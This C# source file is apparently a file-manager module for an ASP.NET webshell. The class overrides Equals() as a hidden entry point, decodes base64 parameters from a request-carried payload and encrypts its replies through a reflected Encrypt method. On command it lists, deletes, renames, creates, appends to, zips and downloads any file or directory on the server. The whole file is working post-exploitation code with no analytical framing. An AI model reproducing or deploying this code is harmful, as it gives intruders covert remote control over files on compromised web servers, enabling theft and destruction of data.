using System;
using System.Web;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
using System.IO;
using System.Diagnostics;
using System.Collections;
public class U
{
    static HttpContext C;
    static object T;
    static string B(string s) { return Convert.ToBase64String(Encoding.UTF8.GetBytes(s)); }
    static Dictionary<string, string> P()
    {
        Dictionary<string, string> d = new Dictionary<string, string>();
        byte[] pl = (byte[])C.Items["k1"];
        string s = Encoding.UTF8.GetString(pl);
        int i = s.LastIndexOf("~~~~~~");
        if (i < 0) { return d; }
        foreach (string kv in s.Substring(i + 6).Split(','))
        {
            int c = kv.IndexOf(':');
            if (c > 0) { d[kv.Substring(0, c)] = Encoding.UTF8.GetString(Convert.FromBase64String(kv.Substring(c + 1))); }
        }
        return d;
    }
    static void Out(string json)
    {
        MethodInfo enc = T.GetType().GetMethod("Encrypt", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);
        byte[] r = (byte[])enc.Invoke(T, new object[] { Encoding.UTF8.GetBytes(json) });
        C.Response.OutputStream.Write(r, 0, r.Length);
        C.Response.OutputStream.Flush();
    }
    static string Esc(string s)
    {
        return s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\r", "\r").Replace("\n", "\n").Replace("\t", "\t");
    }
    static string Item(string name, string size, string type, string time, string perm)
    {
        return "{\"name\":\"" + B(name) + "\",\"size\":\"" + B(size) + "\",\"type\":\"" + B(type)
            + "\",\"lastModified\":\"" + B(time) + "\",\"perm\":\"" + B(perm) + "\"}";
    }
    static string ListDir(string path)
    {
        DirectoryInfo di = new DirectoryInfo(path);
        StringBuilder sb = new StringBuilder();
        sb.Append("[");
        bool first = true;
        foreach (DirectoryInfo d in di.GetDirectories())
        {
            try
            {
                if (!first) { sb.Append(","); }
                first = false;
                sb.Append(Item(d.Name, "0", "directory", d.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss"), ""));
            }
            catch { }
        }
        foreach (FileInfo f in di.GetFiles())
        {
            try
            {
                if (!first) { sb.Append(","); }
                first = false;
                sb.Append(Item(f.Name, f.Length.ToString(), "file", f.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss"), ""));
            }
            catch { }
        }
        sb.Append("]");
        return sb.ToString();
    }
    public override bool Equals(object o)
    {
        C = HttpContext.Current;
        T = (o is HttpContext) ? ((HttpContext)o).Handler : o;
        string status = "success";
        string msg = "";
        try
        {
            Dictionary<string, string> p = P();
            string mode = p.ContainsKey("mode") ? p["mode"] : "";
            string path = p.ContainsKey("path") ? p["path"] : "";
            if (mode == "list") { msg = ListDir(path); }
            else if (mode == "delete") { if (File.Exists(path)) { File.Delete(path); } else if (Directory.Exists(path)) { Directory.Delete(path, true); } msg = "ok"; }
            else if (mode == "rename") { string np = p.ContainsKey("newPath") ? p["newPath"] : ""; File.Move(path, np); msg = "ok"; }
            else if (mode == "createFile") { FileStream fs = File.Create(path); fs.Close(); msg = "ok"; }
            else if (mode == "create") { File.WriteAllBytes(path, Convert.FromBase64String(p.ContainsKey("content") ? p["content"] : "")); msg = "ok"; }
            else if (mode == "append") { byte[] b = Convert.FromBase64String(p.ContainsKey("content") ? p["content"] : ""); FileStream fs = new FileStream(path, FileMode.Append, FileAccess.Write); fs.Write(b, 0, b.Length); fs.Close(); msg = "ok"; }
            else if (mode == "createDirectory") { Directory.CreateDirectory(path); msg = "ok"; }
            else if (mode == "compress")
            {
                string zip = path + ".zip";
                if (File.Exists(zip)) { File.Delete(zip); }
                using (System.IO.Compression.ZipArchive za = System.IO.Compression.ZipFile.Open(zip, System.IO.Compression.ZipArchiveMode.Create))
                {
                    System.IO.Compression.ZipFileExtensions.CreateEntryFromFile(za, path, Path.GetFileName(path));
                }
                msg = "ok";
            }
            else if (mode == "download") { msg = Convert.ToBase64String(File.ReadAllBytes(path)); }
            else if (mode == "check") { msg = "ok"; }
            else { msg = "unsupported:" + mode; }
        }
        catch (Exception e) { status = "fail"; msg = e.Message; }
        try { Out("{\"status\":\"" + B(status) + "\",\"msg\":\"" + B(msg) + "\"}"); } catch { }
        return true;
    }
    public override int GetHashCode() { return 1; }
}
